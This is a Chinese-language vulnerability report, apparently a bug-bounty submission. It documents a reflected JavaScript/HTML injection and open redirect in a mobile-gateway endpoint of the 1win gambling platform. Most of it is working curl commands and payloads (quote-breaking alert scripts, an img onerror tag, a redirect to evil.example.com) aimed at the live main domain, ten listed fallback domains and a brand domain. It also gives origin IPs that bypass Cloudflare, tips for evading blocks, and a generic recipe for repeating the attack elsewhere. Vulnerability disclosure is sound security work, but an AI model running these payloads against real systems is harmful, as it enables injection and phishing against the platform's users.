# 1win /mobile-gateway/games/resolve/v1：requestDomain 反射型输出编码缺口（HTML/JS 注入 + 开放跳转）

## 0. 一句话结论

`POST /mobile-gateway/games/resolve/v1` 的 `requestDomain` 字段被**零转义**拼进响应 JSON 的 `data`：

```json
{"queueName":"MOBILE-GATEWAY","data":"<html>\n<script>\nlocation.replace('https://<requestDomain>/?error=...')\n</script>\n</html>"}
```

`data` 本身就是要交给客户端 WebView 渲染的 HTML 片段（APK `libapp.so` 常量池含 GameScreenWebViewWidget / OneTechWebViewWidget / flutter_inappwebview / OneTechJavaScriptChannel(jsMessage)）。因此：

- `requestDomain=a');alert(document.domain);//` → 单引号闭合 JS 字符串，任意脚本执行；
- `requestDomain=evil.example.com` → 跳转域完全由请求方决定（开放跳转）；
- `requestDomain=</script><img src=x onerror=alert(1)>` → 直接跳出 script 上下文做 HTML 注入。

零账号 / 零 Cookie / 零 Token。**同一 payload 在 10 个官方备用主域上零改动复用，10/10 命中；独立品牌域 1win.pro 同样命中。**

## 1. 前置条件

- 目标 `1win.com`、任一官方备用主域、或独立品牌域 `1win.pro` 可达（边缘预路由对 `/mobile-gateway/...` 放行；**不要**写成 `/api/MOBILE-GATEWAY/`，大写会 307 回 SPA）。
- 无需任何凭据。
- `curl --noproxy '*'` **必须**：平台 mitm/本机代理对该域 TLS 不通或改写响应，是最常见的一整轮假阴性来源。
- 三条通道都可跑，互为佐证：
  - IPv6 干净链路：`--resolve 1win.com:443:[2606:4700::6810:85e5]`
  - 主域源站直连：`--resolve 1win.com:443:82.198.43.15` 且加 `-k`（证书不匹配）
  - 备用域源站直连：`--resolve <备用域>:443:194.67.193.198` 且加 `-k`
  - 独立品牌域直连：`--resolve 1win.pro:443:194.67.193.51` 且加 `-k`
  - IPv4 直连出口常被 IP 级硬封：403 + 十几字节 / `x-cut-me-mick`，不是本条不成立。
- 串行 ≤1.2 req/s。

## 2. 判据链（三条足以定性，以主域为例）

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
R="--resolve 1win.com:443:[2606:4700::6810:85e5]"   # 或 --resolve 1win.com:443:82.198.43.15 -k
URL='https://1win.com/mobile-gateway/games/resolve/v1'
```

### 2.1 基线：证明 data 是 HTML 片段接收器

```bash
curl -6 -sS --noproxy '*' -A "$UA" $R -X POST -H 'Content-Type: application/json' \
  -d '{"ip":"1.2.3.4","ipCountry":"US","deviceType":"android","requestDomain":"1win.com","data":{"id":"1","isDemo":false,"localeId":1}}' \
  "$URL" -w '\n%{http_code}|%{size_download}'
```

回显（200|247）：

```json
{"queueName":"MOBILE-GATEWAY","data":"<html>\n          <script>\n              location.replace('https://1win.com/?error=txt.error.casino.gameIsDeleted&errorCode=715&traceId=b0ff38ce...')\n          </script>\n      </html>"}
```

判据：`data` 是一段带 `<script>` 的 HTML；`requestDomain` 原样落在 `location.replace('https://<这里>/` 位置，且是整段里唯一的可控 URL 片段。

### 2.2 命中：单引号闭合，alert 成为独立语句

```bash
curl -6 -sS --noproxy '*' -A "$UA" $R -X POST -H 'Content-Type: application/json' \
  -d '{"ip":"1.2.3.4","ipCountry":"US","deviceType":"android","requestDomain":"a'"'"');alert(document.domain);//","data":{"id":"1","isDemo":false,"localeId":1}}' \
  "$URL" -w '\n%{http_code}|%{size_download}'
```

回显（200|268）：

```json
{"queueName":"MOBILE-GATEWAY","data":"<html>\n          <script>\n              location.replace('https://a');alert(document.domain);///?error=txt.error.casino.gameIsDeleted&errorCode=715&traceId=55fb3e08...')\n          </script>\n      </html>"}
```

判据：`'` 与 `//` 逐字节原样出现，`location.replace` 的字符串实参被闭合，`alert(document.domain)` 落在语句起始位置。

### 2.3 同 sink 变体（同一根因，三种危害面）

| requestDomain 值 | 回显 | 证明什么 |
|---|---|---|
| `</script><img src=x onerror=alert(1)>` | 200\|276，`data` 中原样出现该标签 | 可跳出 script 上下文，HTML 注入 |
| `evil.example.com` | 200\|255，`location.replace('https://evil.example.com/?error=...')` | 任意域开放跳转（钓鱼/凭证诱导一跳） |
| `a"` | 200\|242，双引号同样原样落地 | 未做任何 JS 字面量编码 |

## 3. 阴性对照（证明是参数级缺陷，不是整站回显）

- `deviceType=a');alert(1);//` → 200|247，`requestDomain` 位仍是 `https://1win.com`，不反射。
- `ipCountry=a');alert(1);//` → 200|247，不反射。
- `data.isDemo` 注入 → 200|247，不反射。
- `GET /api/mobile-gateway/games/resolve/v1?id=1&isDemo=false&localeId=1&requestDomain=<注入>` → 200|155，恒返 `location.replace('https://1win.com/?error=txt.error.unauthorized')`，不反射（该前缀走 query，不走 body 的 requestDomain）。
- 空 body → 400|320，明文回吐 DTO 契约（`ip`/`ipCountry`/`deviceType`/`requestDomain`/`data`）。

## 4. 集群扩面：10 个官方备用主域 10/10 同一 sink

### 4.1 备用域清单来源（服务端自证，非猜测）

```bash
curl -6 -sS --noproxy '*' -A "$UA" --resolve "1win.com:443:[2606:4700::6810:85e5]" \
  "https://1win.com/api/mobile-gateway/v2/fallbackDomains" -w '\n[%{http_code}|%{size_download}]\n'
```

回显 200|379：

```json
{"mainHosts":["vpyewihe.com","agjlyipz.com","lrdmezbo.com","fghiarzk.com","csuxadmp.com","cvpntliz.com","jazkksnw.com","ncsitrjx.com","ouctyqdj.com","gtoaqifp.com"],
 "paymentHosts":["paywidget.pro"],
 "bettingHosts":["digitain-frontend.controlbet.top"],
 "newBettingHosts":["sports-frame-webview-app.monxxnom.com"],
 "paymentUrls":["https://paywidget.pro/paywidget/{page}"],"version":4}
```

零 Cookie / 零 Authorization 即拿到 10 个官方备用主域 —— 这是后续所有步骤的入口依据。

### 4.2 同源性三重确认

```bash
for d in vpyewihe.com agjlyipz.com lrdmezbo.com fghiarzk.com csuxadmp.com cvpntliz.com \
         jazkksnw.com ncsitrjx.com ouctyqdj.com gtoaqifp.com; do getent ahostsv4 $d | awk '{print $1}' | sort -u; done
```

- **DNS**：10 域全部 → `194.67.193.198`；对照随机不存在域 `random-nonexistent-9911.com` / `vpyewihe999.com` → 无解析（000），排除通配。
- **配置 md5**：10 备用域 + 1win.com 各取 `GET /api/mobile-gateway/v1/mobileConfig` → md5 全部 `98c9ce0fa82c9a5dfe2068a38cd3a566`（11 份逐字节一致，排除空壳/仿冒）。
- **错误体 md5**：`/api/mobile-gateway/v5/menuConfig` 的 400 DTO 错误体，1win.com 与 vpyewihe.com 均 `bf754f12508d1ffad6df7c6598885c34`；`/v4/socket.io/?EIO=4&transport=polling` 备用域 200|118 同格式 sid/pingInterval 25000。

### 4.3 复现矩阵（10/10）

payload 与第 2.2 节完全相同（`requestDomain":"a');alert(document.domain);//"`），只换 Host/域名：

```
vpyewihe.com  → 200|268 含 location.replace('https://a');alert(document.domain);///?error=...
agjlyipz.com  → 200|268 含 alert(document.domain) 未转义
lrdmezbo.com  → 200|268 同上
fghiarzk.com  → 200|268 同上
csuxadmp.com  → 200|268 同上
cvpntliz.com  → 200|268 同上
jazkksnw.com  → 200|268 同上
ncsitrjx.com  → 200|268 同上
ouctyqdj.com  → 200|268 同上
gtoaqifp.com  → 200|268 同上
（基线 requestDomain=1win.com → 200|247/251，无注入）
```

### 4.4 稳定性复验

`vpyewihe.com` / `gtoaqifp.com` / `jazkksnw.com` 三域各连发 3 次（`requestDomain=x');alert(9);//`）→ **9/9 全部 len=254, inj=1**；同批主域 1win.com 回归基线 200|254 同样含 `alert(9)` ⇒ 缺陷未修复、跨域跨时间稳定。

### 4.5 源站直连绕过 Cloudflare（排除边缘缓解）

```bash
curl -sk --noproxy '*' -A "$UA" --resolve "vpyewihe.com:443:194.67.193.198" \
  -X POST -H 'Content-Type: application/json' \
  --data-binary '{"ip":"1.2.3.4","ipCountry":"US","deviceType":"android","requestDomain":"a'"'"');alert(1);//","data":{"id":"1","isDemo":false,"localeId":1}}' \
  https://vpyewihe.com/mobile-gateway/games/resolve/v1
```

→ 200|254，`data` 含 `location.replace('https://a');alert(1);///?error=...`。`gtoaqifp.com` @194.67.193.198 的 `/api/mobile-gateway/v1/mobileConfig` → 200（10 域在源站均可直连）⇒ 缺陷在源站应用层，CF 边缘未提供缓解。

### 4.6 边缘白名单（诚实边界，避免夸大）

备用域并非主站完整镜像：只放行 `/api/mobile-gateway/*`、`/mobile-gateway/games/resolve/v1`、`/health`（200 "OK"）、`/v4/socket.io/`、`/cdp/sse-gateway/v1/stream/events`（401）；其余路径（`/`、`/login`、`/register`、`/api/web/v1/geo`、`/api/web/v2/sdui/templates/by-types`、`/api/USER-SERVICE-API/api-v3-oauth-config`、`/status`、`/configs`）一律 **HTTP 204 空 body**；13 种路径规范化绕过变体（`../`、`%2e%2e`、`..%2f`、`//`、`./`、尾斜杠、大小写、`;`、`%20`）全部维持 204，源站侧同样，**未**绕过白名单读到其它 API 面。

## 5. 独立品牌域 1win.pro（finding 4121，同一 sink 的新受影响域）

### 5.1 域来源与独立性

- `1win.pro` 来自官方 APK 实时推送 URL 的 `domain` 参数常量（非字典猜测）。
- DNS：A = `194.67.193.51`；NS = `robin.ns.cloudflare.com` / `pranab.ns.cloudflare.com`（与 1win.com 并列的独立品牌域配置，不是 fallbackDomains 里的 10 个之一）。
- HTTP：`server: cloudflare` + `via: 1.1 Caddy`。

### 5.2 同一 sink 复现（原样 payload）

```bash
# 基线
curl -sk --noproxy '*' --resolve 1win.pro:443:194.67.193.51 \
  -X POST -H 'Content-Type: application/json' \
  -d '{"ip":"1.2.3.4","ipCountry":"US","deviceType":"android","requestDomain":"1win.pro","data":{"id":"1","isDemo":false,"localeId":1}}' \
  https://1win.pro/mobile-gateway/games/resolve/v1 -w '\n%{http_code}|%{size_download}\n'
# → 200|247，data 含 location.replace('https://1win.pro/?error=txt.error.casino.gameIsDeleted&errorCode=715&traceId=...')

# 命中
... -d '{"ip":"1.2.3.4","ipCountry":"US","deviceType":"android","requestDomain":"a'"'"');alert(document.domain);//","data":{...}}' ...
# → 200|268，data = location.replace('https://a');alert(document.domain);///?error=...'
```

### 5.3 同源对照（证明是同一应用，不是本域特例）

同一 payload 对 `1win.com`（`--resolve 1win.com:443:82.198.43.15` 源站直连）→ 200|268，body 含同样的 `location.replace('https://a');alert(document.domain);///`，仅 traceId 不同。

同域其它面确认同一后端（排除仿冒站）：

- `POST /api/web/v1/auth/login` 空 body → 400|146 `{"error":{...,"code":"common.badRequest"}}`，与 1win.com 逐字节同构（仅 errorId 不同）；
- 同端点带 `{"login":"probe_nonexist_9931","password":"..."}` → 403|141 `{"code":"captcha.required"}`，与 1win.com 同构；
- `GET /api/MS-AUTH/captcha-isEnabled?route=/api/v1/user/register&service=MS-AUTH&type=` → 200|19 `{"isEnabled":false}`，与 1win.com 逐字节相同。

## 6. 影响判定（按证据分级）

- ✅ 已证实：未鉴权即可让服务端生成**含任意 JS 语句**与**任意跳转域**的 HTML 片段并回给客户端；主域 + 10 个官方备用域共 11 个资产 + 独立品牌域 1win.pro，同一 sink、同一 payload、零改动复用。
- ✅ 已证实：客户端以 WebView 渲染该 HTML（APK `libapp.so` 中 GameScreenWebViewWidget / OneTechWebViewWidget / flutter_inappwebview / OneTechJavaScriptChannel(jsMessage) 常量佐证），构成移动端 WebView 内容注入 + 开放跳转。
- ✅ 已证实：主域被封锁/下线时暴露面完整保留在备用域集群与独立品牌域上；防御方封禁单域无法缓解，必须按域名族处置。
- ⚠️ **未证明**：未在真实设备上跑通 WebView 内 JS 执行并触达 `jsMessage` 原生桥（无设备、未构造真实诱导链）；未构造任何真实钓鱼页或真实跳转。定级时不要把「WebView 注入」直接说成「原生桥接管」。

## 7. 证伪条件

若同一个 `requestDomain` 值在任一域响应的 `data` 中被 HTML/JS 转义（出现 `\'` 或 `&#39;`），或响应不再返回 HTML 片段而只回纯文本错误码，或该域不再解析到对应源站 IP，则对应结论不成立。

## 8. 失败时的常见原因（按频率）

1. **走了代理**：不加 `--noproxy '*'` → 000 / TLS EOF / 响应被改写，全阴性。第一名。
2. **写了大写前缀** `/api/MOBILE-GATEWAY/...` → 307 跳 `/fr-CI/...`（SPA 主路由），根本没到网关。必须 `/mobile-gateway/...`。
3. **IPv4 出口被硬封**：403 + 十几字节 / `x-cut-me-mick`；换 IPv6 或源站直连。
4. **用 GET 打 body 参数**：小写 `/api/mobile-gateway/...` 是 GET+query 的另一套服务，`requestDomain` 在那里不反射（恒 unauthorized 错误页）；本条必须 POST JSON 到无 `/api` 的 `/mobile-gateway/...`。
5. **shell 引号吃掉 payload**：`a');alert(1);//` 含单引号，直接写进 `-d '...'` 会断行；用 `--data-binary @body.json` 或 `'"'"'` 转义。
6. **打备用域/品牌域的非白名单路径**：会得到 204 空 body 或 404，不是漏洞消失；只打 `/mobile-gateway/games/resolve/v1` 或 `/api/mobile-gateway/*`。

## 9. 原始回显（关键字节）

```
HTTP/2 200
content-type: application/json; charset=utf-8
access-control-allow-origin: *
via: 1.1 Caddy

基线 : 247B  ...location.replace('https://1win.com/?error=txt.error.casino.gameIsDeleted&errorCode=715&traceId=...')
命中 : 268B  ...location.replace('https://a');alert(document.domain);///?error=...')
标签 : 276B  ...</script><img src=x onerror=alert(1)>...
跳转 : 255B  ...location.replace('https://evil.example.com/?error=...')
双引 : 242B  ...https://a"?error=...
备用域命中（10/10）: 268B 同上，仅 traceId 不同
1win.pro 基线: 247B；1win.pro 命中: 268B 同上
源站直连命中: 254B ...location.replace('https://a');alert(1);///?error=...
```

## 10. 一句话复用要点

凡「接口把某个参数拼进一段要交给 WebView 渲染的 HTML/JS」的场景，先发一个合法的 URL 型值看它落在 `location.replace('...')` 里，再用 `a');alert(1);//` 打闭合——只要单引号原样回来，输出编码缺口就成立，且顺带白送一个开放跳转。遇到有官方 fallback 域名的产品，先用配置接口（如 `/api/mobile-gateway/v2/fallbackDomains`）拉全备用域，再逐域复放；还要从 APK/客户端常量里捞独立品牌域（本例 1win.pro），单域被封不等于暴露面消失。